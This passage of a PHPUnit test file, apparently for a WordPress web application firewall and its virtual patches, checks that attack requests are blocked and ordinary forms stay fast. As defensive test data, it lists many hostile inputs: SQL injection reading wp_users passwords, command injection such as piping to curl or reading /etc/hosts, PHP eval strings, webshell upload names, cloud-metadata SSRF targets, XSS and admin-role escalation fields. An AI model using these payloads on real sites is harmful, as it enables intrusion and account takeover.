            'action=save&min_user_level=10', 'action=get_users&meta_key=wp_capabilities&orderby=name'] as $body) {
            self::assertAllowed($this->send(self::AJAX, $body), $body);
        }
        foreach (['action=x&data=' . rawurlencode('role=administrator&email=a@b.example&password=x'), 'action=x&data=' . rawurlencode('user_role=administrator&password=x'), 'action=x&user_role=administrator&pass1=x', 'action=x&userdata[role]=administrator',
            'action=x&roles[]=administrator&user_email=a@b.example', 'action=x&meta_value=10&meta_key=wp_user_level', 'action=x&wp_2_user_level=10'] as $body) {
            self::assertStopped('SX-WAF-WP-007', $this->send(self::AJAX, $body), $body);
        }
    }

    public function testFillerCannotHideAnAttackFromAVirtualPatch(): void
    {
        $rules = self::publishedPatches();
        $frame = '<iframe src=//phish.example>';
        $form = ['action' => 'fluentform_submit', 'form_id' => '3'];
        $filler = array_fill_keys(array_map(static function (int $number): string {
            return 'z' . $number;
        }, range(1, 17)), str_repeat('a', 1000));
        foreach (['one value' => $form + ['password' => str_repeat('a', 17000) . $frame], 'other fields' => $form + $filler + ['password' => $frame], 'packed' => $form + ['data' => http_build_query(['names' => str_repeat('a', 5000), 'password' => $frame])]] as $name => $body) {
            self::assertStopped('SX-VP-D504356649D71FB1', $this->send(self::AJAX, $body, self::FORM, [], $rules), $name);
        }
        self::assertStopped('SX-VP-6A65663C058F6AFE', $this->send('/wp-login.php', $filler + ['action' => 'logout', 'redirect_to' => str_repeat('a', 3000) . $frame], self::FORM, [], $rules), 'logout as a form');
    }

    /** Some servers run without the fast pattern engine of PHP. Ordinary forms must stay far below the time limit there too. */
    public function testOrdinaryFormsStayQuickWithoutTheFastPatternEngine(): void
    {
        $text = "Größe und Länge: Ich möchte 3 Stück bestellen, siehe Seite 12. Vielen Dank, Anna (Wien)\n";
        $rules = self::asNewPatterns(array_merge(MinimalWaf::defaultRules(), self::publishedPatches()));
        $before = (string) ini_set('pcre.jit', '0');
        try {
            foreach ([2, 8, 16, 24] as $size) {
                $fields = array_fill_keys(array_map(static function (int $number): string {
                    return 'billing_' . $number;
                }, range(1, $size * 16)), 'some ordinary value 12 and more text here');
                $builder = array_fill(0, $size * 6, ['id' => 'a1b2', 'type' => 'text', 'settings' => ['title' => 'Hello world', 'color' => '#fff', 'url' => 'https://example.com/a?b=1&c=2']]);
                foreach ([
                    'checkout' => ['/?wc-ajax=update_order_review', ['post_data' => http_build_query($fields), 'country' => 'AT']],
                    'comment' => ['/wp-comments-post.php', ['comment' => str_repeat($text, $size * 10), 'author' => 'Anna', 'email' => 'a@b.example']],
                    'form' => [self::AJAX, ['action' => 'fluentform_submit', 'form_id' => 3, 'data' => http_build_query(['names' => ['first_name' => 'Anna'], 'message' => str_repeat($text, $size * 6)])]],
                    'builder' => [self::AJAX, ['action' => 'save_builder', 'data' => json_encode($builder)]],
                ] as $name => [$uri, $body]) {
                    // A busy computer can delay one run, but not every run.
                    for ($run = 0; $run < 8; $run++) {
                        $result = $this->send($uri, $body, self::FORM, [], $rules);
                        if (!$result['budget_exhausted']) {
                            break;
                        }
                    }
                    self::assertAllowed($result, $name . ' ' . $size . ' KB');
                }
            }
        } finally {
            ini_set('pcre.jit', $before);
        }
    }

    /**
     * PHP keeps the fast form of a pattern that an earlier test used. The letter S changes nothing but gives a new pattern.
     *
     * @param array<int,array<string,mixed>> $rules
     * @return array<int,array<string,mixed>>
     */
    private static function asNewPatterns(array $rules): array
    {
        return array_map(static function (array $rule): array {
            foreach (['patterns', 'needs', 'field_patterns'] as $key) {
                if (isset($rule[$key])) {
                    $list = [$rule[$key]];
                    array_walk_recursive($list, static function (string &$pattern): void {
                        $pattern .= 'S';
                    });
                    $rule[$key] = $list[0];
                }
            }

            return $rule;
        }, $rules);
    }

    /** A quick check may not search the rest of a long row of signs again from every sign. */
    public function testTheQuickChecksStayQuickOnLongRowsOfSigns(): void
    {
        $checks = [];
        foreach (self::asNewPatterns(MinimalWaf::defaultRules()) as $rule) {
            $needs = (array) ($rule['needs'] ?? []);
            array_walk_recursive($needs, static function (string $check) use (&$checks): void {
                $checks[$check] = $check;
            });
        }
        $before = (string) ini_set('pcre.jit', '0');
        try {
            foreach (["\n", "\r\n", "\t\n", ' ', '\\n', '\\', '\\\\', '/', '=', '= ', '&', '; ', '|', '(', '( ', '-', '# ', '"', "\n("] as $sign) {
                foreach ([str_repeat($sign, intdiv(32000, strlen($sign))), 'order' . str_repeat($sign, intdiv(32000, strlen($sign))), ' or' . str_repeat($sign, intdiv(32000, strlen($sign)))] as $text) {
                    foreach ($checks as $check) {
                        $fastest = INF;
                        for ($run = 0; $run < 5 && $fastest > 0.06; $run++) {
                            $start = microtime(true);
                            self::assertNotFalse(preg_match($check, $text), $check);
                            $fastest = min($fastest, microtime(true) - $start);
                        }
                        // A check that reads the text once needs a few milliseconds, one that reads it again and again more than 100.
                        self::assertLessThan(0.06, $fastest, $check . ' on ' . json_encode($sign));
                    }
                }
            }
        } finally {
            ini_set('pcre.jit', $before);
        }
    }

    /** Each pattern with a quick check of its own, and texts that it must find. The check must match in every one of them. */
    public function testTheQuickCheckOfAPatternMatchesWheneverThePatternDoes(): void
    {
        $texts = [
            'SX-WAF-CRS-001' => [
                0 => ["1 union#x\nselect 2", 'x=\\Nunion/**/distinct/**/select 1', '1 UNION values row(1)', "1' union values(1,2)"],
                1 => ['(select "a" from `b`', "(select#x\nuser_pass#y\nfrom#z\nwp_users"],
                2 => ['(select count(*) from users', "=(SELECT\ta\nfrom b"],
                3 => ['insert into users values(1)', 'INSERT/**/INTO/**/wp_users/**/(a)/**/VALUES(1)'],
                4 => ['update users set a=1', 'UPDATE/**/users/**/set/**/a=1'],
                5 => ['update a join b on a.id=b.id set a.x=1'],
                6 => ['delete from users where id>1', 'DELETE a from users order by 1'],
                7 => ['delete from wp_users', 'DELETE/**/FROM wp_users;'],
                8 => ['drop table users', 'DROP/**/TABLE if exists `x`'],
                9 => ['=1; truncate `wp_users`', "1;\n create table wp_x", "');insert x into"],
                10 => ["; #x\ndelete from users", ';DELETE a from users a'],
                11 => ['=1;delete from x', "1; #x\ndelete from"],
                'sql comparison' => ['1 or 1=1', "' AND '1'='1", '{"id":"5 xor a = 1"}', '-5 or a=1', "a=1\nor\na=b"],
                'sql condition' => ["'or'1'='1", "'||'1'='1", '1 or 5=5', '1 having 1=1', '-1) or true', '-1 or not false', '1||1', "'||\xC2\xA0'1'='1'", "'or(1=1", "' or/**/1=1", "'or\xC2\xA0'1'='1'", '1 and 5 between 5 and 5', "' && 1#", '1 xor 2>1', '1 or 7 like 7'],
                12 => ["=admin'-- -", ":\"admin'))#", "=5'#", "?a' -- b:"],
                13 => ["or '1'='1", 'AND "b" = "'],
                14 => ['order by (case when 1', "(CASE\nWHEN 1=1 then 1 end)", '=case a when 1 then 2 else 3 end,'],
                15 => ['sort_by=rand(1=1)', '"orderby" : "if (user_pass like 0x24, ID, 1)', 'orderby : case when', '"order"  : "field(a,'],
                'sql comment' => ['or/*', 'union #', "delete\n--"],
                'sql later comment' => ['1 or -1#', "' and x --", ') select a */', '1 union b /*'],
                19 => ['ascii(substr(user(),1', 'ord(mid(a,1,1))>5', 'left((select', 'extractvalue(1,', 'updatexml(', 'gtid_subset(concat(', 'name_const((', 'make_set( 5=5,', 'load_file(0x2f', "into outfile '/a", "INTO/**/DUMPFILE 'a/", "(select/**/version()", "ascii\\n(database())", '(select case when', 'hex(@@version', 'json_keys(select'],
            ],
            'SX-WAF-CRS-003' => [
                2 => ['<a alert(', '"eval(', '<a b=confirm`', "'prompt (", ';setTimeout(', 'href=setInterval(', 'src = ALERT`'],
            ],
            'SX-WAF-CRS-004' => [
                0 => ['x=127.0.0.1;ls', "ip=127.0.0.1\nsleep 5", 'x=1|more /etc/hosts', '&& w\'g\'et http://a', '|{curl,-o/a}', 'x=1.1.1.1;;id', ";\n\n\n  cat /etc/hosts", '; ( cat /etc/hosts', '|"wget" http://a.example', ';/bin/ls', '&/???/c?t', 'x=1\\ncat /etc/hosts', '|whoami', ';\\nl /etc/hosts', '; cat$IFS/etc/hosts', "x=1.1.1.1\r\nid", '1;env', '; cmd.exe /c', "x=1\n\n(curl http://a", '`cat', '$(id]', '$(cat+x'],
                1 => ['$(id)', '|curl http://a', '127.0.0.1&&uname', '; php a.php'],
                2 => ['cmd=set', 'exec = ls', 'system=echo', "passthru\n=id", 'shell_exec="ls'],
                3 => ['cb":"system', 'callback=\\\\system', 'function: assert', 'handler=shell_exec', 'fn = "wp_insert_user"', 'cb=call_user_func_array'],
            ],
            'SX-WAF-CRS-011' => [
                0 => ['filename=a.php', 'name="shell.pht', 'name=x.shtml', 'filename=a.cgi'],
                1 => ['"name":"a.php"', '[name]=a.phar', '"filename":".htaccess"', '"file_name" : "a/.user.ini"'],
                2 => ['a.php.jpg', 'a.phtml.png'],
                4 => ['filename=x/.htaccess', 'name = web.config ', 'name=.user.ini', 'filename=".htpasswd"'],
                5 => ['x=auto_prepend_file=a', '"a":"auto_append_file = /a', 'x=AddHandler x-php', 'x=<FilesMatch "a"> SetHandler php', 'x=addtype x-php'],
                6 => ["filename*=UTF-8''a.pht", 'filename="tool.exe"', 'filename = php.ini'],
            ],
            'SX-WAF-CRS-012' => [
                0 => ['0=id', 'cmd = whoami', '&pwd=cat /etc/hosts', '?exec=shell_exec', '&shell=powershell'],
                3 => ['action=shell', 'act = cmd', '?action=filemanager', 'a=terminal'],
            ],
            'SX-WAF-WP-005' => [1 => ['log=admin&pwd=123456']],
            'SX-WAF-CRS-015' => [1 => ['username=*)(', '"log":"(|(', 'filter=)(', 'user=%2A%29%28']],
            'SX-WAF-CRS-017' => [
                2 => ['x=system("id")', "x=';phpinfo();", 'x=phpinfo( )', 'x=phpinfo(INFO_ALL)', 'x=phpinfo(-1)', 'x=ob_start()', 'x=md5(1);', 'x=@assert(base64_decode($a));', "x=('sys'.'tem')('id');", 'x=eval ( $x );', '=$_POST [1](', '<? echo 1', '<?	$a', '$_GET[a]('],
            ],
        ];
        $seen = [];
        foreach (MinimalWaf::defaultRules() as $rule) {
            foreach (is_array($rule['needs'] ?? null) ? $rule['needs'] : [] as $key => $checks) {
                self::assertArrayHasKey($key, $texts[$rule['id']] ?? [], $rule['id'] . ' needs an example for ' . $key);
                $patterns = array_filter(array_column(array_merge([$rule['patterns']], array_values($rule['field_patterns'] ?? [])), $key));
                self::assertNotSame([], $patterns, $rule['id'] . ' has no pattern ' . $key);
                foreach ($texts[$rule['id']][$key] as $text) {
                    $found = array_filter($patterns, static function (string $pattern) use ($text): bool {
                        return preg_match($pattern, $text) === 1;
                    });
                    self::assertNotSame([], $found, $rule['id'] . ' ' . $key . ' must find ' . $text);
                    foreach ((array) $checks as $check) {
                        self::assertSame(1, preg_match($check, $text), $rule['id'] . ' ' . $key . ': ' . $check . ' misses ' . $text);
                    }
                }
                $seen[$rule['id']][$key] = true;
            }
        }
        self::assertEquals(array_map('array_keys', $texts), array_map('array_keys', $seen));
    }

    /** The quick check of a rule must never hide a match of its patterns. */
    public function testTheQuickCheckOfARuleGivesTheSameResult(): void
    {
        $rules = MinimalWaf::defaultRules();
        $plain = array_map(static function (array $rule): array {
            return array_diff_key($rule, ['needs' => 0]);
        }, $rules);
        self::assertNotEquals($plain, $rules);
        foreach (['url=http://localhost/', 'url=http://10.0.0.1/', 'url=dict://127.0.0.1:1/', 'url=http://a@127.0.0.1/', 'url=http://localtest.me/', 'url=http://127-0-0-1.sslip.io/', 'x=http://metadata.goog/', 'x=http://instance-data/', 'x=metadata.google.internal',
            'x=metadata.azure.com', 'x=169.254.170.2', 'x=http://[::]/', 'x=http://0/', 'file : https://a.example/x', 'load=http://a.example/x', '{"path":"ftp://a.example/x"}', 'x=ssh2.sftp://a/b', 'x=compress.bzip2://a', 'x=data://text/plain,a',
            'page=//198.51.100.7/s', 'page=\\\\a.example\\s', 'src=https://a.example/x.txt', 'action=alone_import_pack_install_plugin', 'rest_route=/hc/v1/themehunk-import', 'rest_route=/gutenkit/v1/install-active-plugin', 'role=administrator',
            'wp_capabilities[administrator]=1', 'wp_user_level=10', 'option=siteurl', '{"option_name":"siteurl"}', 'option=new_admin_email', 'option=admin_email', 'option=active_sitewide_plugins', 'option=ab_user_roles', 'users_can_register=1'] as $text) {
            $request = ['method' => 'POST', 'uri' => self::AJAX, 'path' => self::AJAX, 'query_string' => '', 'user_agent' => 'Mozilla/5.0', 'content_type' => 'text/plain', 'body' => $text];
            $settings = new WafSettings(['mode' => 'enforce']);
            $expected = (new MinimalWaf($plain, $settings))->evaluate($request)['rules'];
            self::assertNotSame([], $expected, $text);
            self::assertSame($expected, (new MinimalWaf($rules, $settings))->evaluate($request)['rules'], $text);
        }
    }

    /** @return array<int,array<string,mixed>> The published virtual patches, all switched to block. */
    private static function publishedPatches(): array
    {
        $rules = [];
        foreach (glob(dirname(__DIR__, 2) . '/scripts/threat-intelligence/published/repositories/*/*/current.json') ?: [] as $file) {
            foreach (json_decode((string) file_get_contents($file), true)['definitions'] as $definition) {
                $rules[] = ['id' => $definition['id'], 'category' => 'virtual_patch', 'severity' => 'high', 'score' => 100, 'action' => 'block'] + $definition['matcher'];
            }
        }

        return $rules;
    }

    public function testEveryFixtureOfThePatchFeedGivesItsResultOnTheRealRequestPath(): void
    {
        $rules = self::publishedPatches();
        self::assertCount(9, $rules);
        $fixtures = json_decode((string) file_get_contents(dirname(__DIR__, 2) . '/scripts/threat-intelligence/curation/2026-08-popular-plugins/fixtures.json'), true)['fixtures'];
        $matched = 0;
        foreach ($fixtures as $fixture) {
            $surfaces = $fixture['request']['surfaces'];
            $body = $surfaces['body'] ?? null;
            if (is_string($body) && strpos($body, 'Content-Disposition') === 0) {
                // Upload names have their own test; PHP reads them from $_FILES.
                continue;
            }
            $uri = $fixture['request']['path'] . (isset($surfaces['query']) ? '?' . $surfaces['query'] : '');
            $result = $this->send($uri, $body, is_string($body) && $body[0] === '<' ? 'text/xml' : self::FORM, [], $rules);
            $expected = array_values(array_intersect($fixture['expected_matches'], array_column($rules, 'id')));
            self::assertSame($expected, $result['rules'], $fixture['name']);
            $matched += count($expected);
        }
        self::assertSame(8, $matched);
    }

    public function testVirtualPatchesMatchOtherSpellingsOfTheSameField(): void
    {
        $rules = self::publishedPatches();
        $frame = '%3Ciframe+src%3D%2F%2Fphish.example%3E';
        foreach (['/?utm_sourc%65=', '/?utm.source=', '/?utm+source=', '/?%75tm_source=', '/?x=1&utm.source='] as $uri) {
            self::assertStopped('SX-VP-240F01AC56B6AD16', $this->send($uri . $frame, null, '', [], $rules), $uri);
        }
        self::assertStopped('SX-VP-FC279D1118429984', $this->send('/?f_array[0]=../../x.css', null, '', [], $rules), 'numbered list');
        self::assertStopped('SX-VP-6A65663C058F6AFE', $this->send('/wp-login.php?acti%6fn=logout&redirect_to=' . $frame, null, '', [], $rules), 'encoded action');
        self::assertStopped('SX-VP-6A65663C058F6AFE', $this->send('/wp-login.php', 'action=logout&redirect_to=' . $frame, self::FORM, [], $rules), 'logout as a form');

        $form = 'SX-VP-D504356649D71FB1';
        self::assertStopped($form, $this->send(self::AJAX, ['data' => 'names%5Bfirst%5D=J&password=' . $frame, 'action' => 'fluentform_submit', 'form_id' => '3'], self::FORM, [], $rules), 'fields inside one field');
        self::assertStopped($form, $this->send(self::AJAX . '?action=fluentform_submit', 'form_id=3&password=' . $frame, self::FORM, [], $rules), 'action in the address');
        self::assertStopped($form, $this->send(self::AJAX . '?action=fluentform_submit&form_id=3&password=' . $frame, null, '', [], $rules), 'all in the address');
        self::assertStopped('SX-VP-27B6FFF4087740F1', $this->send('/wp-comments-post.php', ['comment' => 'nice', 'author' => '<img data-src=x src=y onerror=alert(1)>', 'email' => 'a@a.example'], self::FORM, [], $rules), 'comment');
        foreach (['<value>wpcode</value>', '<value><string><![CDATA[wpcode]]></string></value>', '<value><string>wp<!-- -->code</string></value>'] as $value) {
            $xml = '<?xml version="1.0"?><methodCall><methodName>wp.newPost</methodName><params><struct><member><name>post_type</name>' . $value . '</member></struct></params></methodCall>';
            self::assertStopped('SX-VP-BC3DB305A6B970BD', $this->send('/xmlrpc.php', $xml, 'text/xml', [], $rules), $value);
        }

        $long = str_repeat("Größe & Länge: https://example.com/?utm_source=news&a=b und <b>mehr</b>\n", 180);
        foreach ([
            ['/?utm.source=partner+site', null], ['/wp-login.php?action=logout&redirect_to=%2Fshop%2F&_wpnonce=abc', null], ['/wp-login.php', 'action=logout&redirect_to=%2Fshop%2F'],
            [self::AJAX, ['data' => http_build_query(['password' => 'correct horse', 'message' => $long]), 'action' => 'fluentform_submit']],
            ['/wp-comments-post.php', ['comment' => $long . '<iframe> src= onload', 'author' => 'Ann', 'email' => 'a@a.example']],
            [self::AJAX, ['action' => 'save_post', 'content' => $long . '<iframe src=https://video.example/1></iframe>']],
        ] as $number => [$uri, $body]) {
            $result = $this->send($uri, $body, self::FORM, [], $rules);
            self::assertSame([[], [], false], [$result['rules'], $result['pcre_errors'], $result['budget_exhausted']], 'ordinary request ' . $number);
        }
    }
}

final class WafFilesRawBodyStream
{
    /** @var string */
    public static $body = '';

    /** @var resource|null */
    public $context;

    /** @var int */
    private $position = 0;

    public function stream_open(string $path, string $mode, int $options, ?string &$openedPath): bool
    {
        return true;
    }

    public function stream_read(int $count): string
    {
        $part = (string) substr(self::$body, $this->position, $count);
        $this->position += strlen($part);

        return $part;
    }

    public function stream_eof(): bool
    {
        return $this->position >= strlen(self::$body);
    }

    /** @return array<int,int> */
    public function stream_stat(): array
    {
        return [];
    }

    public function stream_set_option(int $option, int $first, ?int $second): bool
    {
        return false;
    }
}
